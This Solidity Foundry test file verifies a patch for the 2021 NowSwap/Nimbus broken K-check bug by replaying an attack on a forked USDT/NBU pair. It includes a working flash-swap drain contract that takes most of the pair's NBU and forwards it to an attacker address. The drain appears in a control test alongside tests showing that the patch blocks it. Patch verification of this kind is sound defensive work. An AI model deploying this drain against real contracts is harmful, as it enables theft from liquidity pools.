// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NowSwap / Nimbus (Sep 2021) broken K check.
//
// The fix (patch/fix.diff): the right-hand side of the `Nimbus: K` check in
// NimbusPair.swap() multiplies the reserve product by 10000**2 instead of 1000**2, the
// same scale as balance0Adjusted * balance1Adjusted. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/NimbusPair.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// The attack is the one the Playground replays (the NowSwapDrain synthetic exploit, a copy
// of test/NowSwap_exp.sol's inline attack) against the USDT/NBU NimbusPair, the pair whose
// code and state the fork state holds. (The NWETH/NBU pair test/NowSwap_exp.sol targets has
// no code in anvil_state.json, so that test's swap does nothing.)
//
// Run: _shared/run_poc.sh 2021-09-NowSwap_exp --match-path test/NowSwap_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external; // USDT and NBU: no bool checked
}

interface INimbusPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

address constant PAIR = 0xc0A6B8c534FaD86dF8FA1AbB17084A70F86EDDc1; // NimbusPair (USDT/NBU)
address constant NBU = 0xEB58343b36C7528F23CAAe63a150240241310049;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant ATTACKER = 0x5676E585bf16387bc159Fd4f82416434Cda5f1A3;

/// The Playground's NowSwapDrain (scripts/poc-configs/synthetic/NowSwap.sol), verbatim logic:
/// ask for 99% of the pair's NBU, repay 1/10 in the flash callback, forward the rest.
contract NowSwapDrain {
    function run() external {
        uint256 amount = IERC20Like(NBU).balanceOf(PAIR) * 99 / 100;
        INimbusPairLike(PAIR).swap(0, amount, address(this), abi.encodePacked(amount));
        IERC20Like(NBU).transfer(ATTACKER, IERC20Like(NBU).balanceOf(address(this)));
    }

    fallback() external {
        IERC20Like(NBU).transfer(PAIR, IERC20Like(NBU).balanceOf(address(this)) / 10);
    }
}

contract NowSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc0a6b8c534fad86df8fa1abb17084a70f86eddc1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 13_225_516);
        vm.label(PAIR, "NimbusPair(USDT/NBU)");
        vm.label(NBU, "NBU");
        vm.label(USDT, "USDT");
        vm.label(ATTACKER, "Attacker");
    }

    function _applyPatch() internal {
        vm.etch(PAIR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker takes ~89% of the pair's NBU.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairBefore = IERC20Like(NBU).balanceOf(PAIR);
        uint256 attackerBefore = IERC20Like(NBU).balanceOf(ATTACKER);
        new NowSwapDrain().run();
        uint256 profit = IERC20Like(NBU).balanceOf(ATTACKER) - attackerBefore;
        uint256 pairAfter = IERC20Like(NBU).balanceOf(PAIR);
        emit log_named_decimal_uint("vulnerable: pair NBU before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair NBU after ", pairAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (NBU)", profit, 18);
        assertGt(profit, pairBefore * 80 / 100, "vulnerable pair should lose most of its NBU");
    }

    /// The same attack against the patched pair reverts with `Nimbus: K`; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairNbu = IERC20Like(NBU).balanceOf(PAIR);
        uint256 pairUsdt = IERC20Like(USDT).balanceOf(PAIR);
        (uint112 r0, uint112 r1,) = INimbusPairLike(PAIR).getReserves();
        uint256 attackerBefore = IERC20Like(NBU).balanceOf(ATTACKER);

        NowSwapDrain drain = new NowSwapDrain();
        vm.expectRevert(bytes("Nimbus: K"));
        drain.run();

        emit log_named_decimal_uint("patched: pair NBU after", IERC20Like(NBU).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: pair USDT after", IERC20Like(USDT).balanceOf(PAIR), 6);
        assertEq(IERC20Like(NBU).balanceOf(PAIR), pairNbu, "pair keeps its NBU");
        assertEq(IERC20Like(USDT).balanceOf(PAIR), pairUsdt, "pair keeps its USDT");
        (uint112 r0After, uint112 r1After,) = INimbusPairLike(PAIR).getReserves();
        assertEq(r0After, r0, "reserve0 unchanged");
        assertEq(r1After, r1, "reserve1 unchanged");
        assertEq(IERC20Like(NBU).balanceOf(ATTACKER), attackerBefore, "attacker gets nothing");
    }

    /// The patched pair still trades: an honest USDT -> NBU swap at the exact maximum the
    /// 0.15% fee (plus the referral cut) allows succeeds and k does not fall; asking for 1%
    /// more reverts with `Nimbus: K`.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        require(INimbusPairLike(PAIR).token0() == USDT && INimbusPairLike(PAIR).token1() == NBU, "token order");
        (uint112 r0, uint112 r1,) = INimbusPairLike(PAIR).getReserves();
        uint256 amountIn = 10e6; // 10 USDT
        uint256 refFee = amountIn * 3 / 1994;
        uint256 balance0Adjusted = (uint256(r0) + amountIn - refFee) * 10000 - amountIn * 15;
        uint256 minBalance1 = (uint256(r0) * r1 * 10000 + balance0Adjusted - 1) / balance0Adjusted; // ceil
        uint256 quote = uint256(r1) - minBalance1;
        emit log_named_decimal_uint("honest: NBU quote for 10 USDT", quote, 18);

        address alice = makeAddr("alice");
        deal(USDT, alice, amountIn);

        vm.startPrank(alice);
        IERC20Like(USDT).transfer(PAIR, amountIn);
        // Asking 1% above the quote fails the corrected check.
        vm.expectRevert(bytes("Nimbus: K"));
        INimbusPairLike(PAIR).swap(0, quote * 101 / 100, alice, "");
        // The exact quote succeeds.
        INimbusPairLike(PAIR).swap(0, quote, alice, "");
        vm.stopPrank();

        assertGt(quote, 0, "non-zero output");
        assertEq(IERC20Like(NBU).balanceOf(alice), quote, "alice receives the quote");
        (uint112 r0After, uint112 r1After,) = INimbusPairLike(PAIR).getReserves();
        assertGe(uint256(r0After) * r1After, uint256(r0) * r1, "k does not fall");
        emit log_named_decimal_uint("honest: alice NBU received", IERC20Like(NBU).balanceOf(alice), 18);
    }
}
